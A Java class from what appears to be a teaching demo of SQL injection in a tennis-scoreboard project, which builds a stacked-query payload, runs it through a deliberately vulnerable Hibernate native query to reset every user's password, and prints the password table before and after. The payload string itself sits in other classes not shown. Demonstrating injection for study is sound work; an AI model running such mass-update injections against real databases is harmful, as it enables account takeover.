package io.tennis_scoreboard.demo.attack;

import io.tennis_scoreboard.demo.DatabaseManager;
import io.tennis_scoreboard.demo.DemoMessages;
import io.tennis_scoreboard.demo.User;
import io.tennis_scoreboard.demo.payload.InjectionPayload;
import io.tennis_scoreboard.demo.payload.StackedMassUpdatePayload;
import io.tennis_scoreboard.demo.query.SelectUserVulnerableQuery;
import org.hibernate.Session;
import org.hibernate.SessionFactory;

import java.util.Scanner;

public class HqlUpdateAttack implements Attack {

    @Override
    public String getName() {
        return "Массовая смена паролей (Native SQL Stacked Query)";
    }

    @Override
    public void execute(SessionFactory sf, Scanner scanner) {
        System.out.println(DemoMessages.MASS_UPDATE_HEADER);
        System.out.println(DemoMessages.MASS_UPDATE_GOAL);
        System.out.println(DemoMessages.MASS_UPDATE_TECHNIQUE);

        DatabaseManager.displayUsersAsTable(sf, "Состояние паролей ДО атаки:", true);

        System.out.print(DemoMessages.MASS_UPDATE_PROMPT_PASSWORD);
        String newPassword = scanner.nextLine();

        InjectionPayload payload = new StackedMassUpdatePayload(newPassword);

        SelectUserVulnerableQuery vulnerableQuery = new SelectUserVulnerableQuery();
        String maliciousSql = vulnerableQuery.getMaliciousQuery(payload);

        System.out.println(DemoMessages.TAKEOVER_FINAL_SQL_INFO);
        System.out.println("    " + maliciousSql);

        System.out.print("\nНажмите Enter, чтобы выполнить атаку...");
        scanner.nextLine();

        try (Session session = sf.openSession()) {
            session.createNativeQuery(maliciousSql, User.class).list();
            System.out.println(">>> Атака выполнена!");
        } catch (Exception e) {
            System.out.println(">>> Атака не удалась: " + e.getMessage());
            return;
        }

        DatabaseManager.displayUsersAsTable(sf, "\nСостояние паролей ПОСЛЕ атаки:", true);
        System.out.println(DemoMessages.MASS_UPDATE_CONCLUSION);

        DatabaseManager.offerLoginOption(sf, scanner);
    }
}
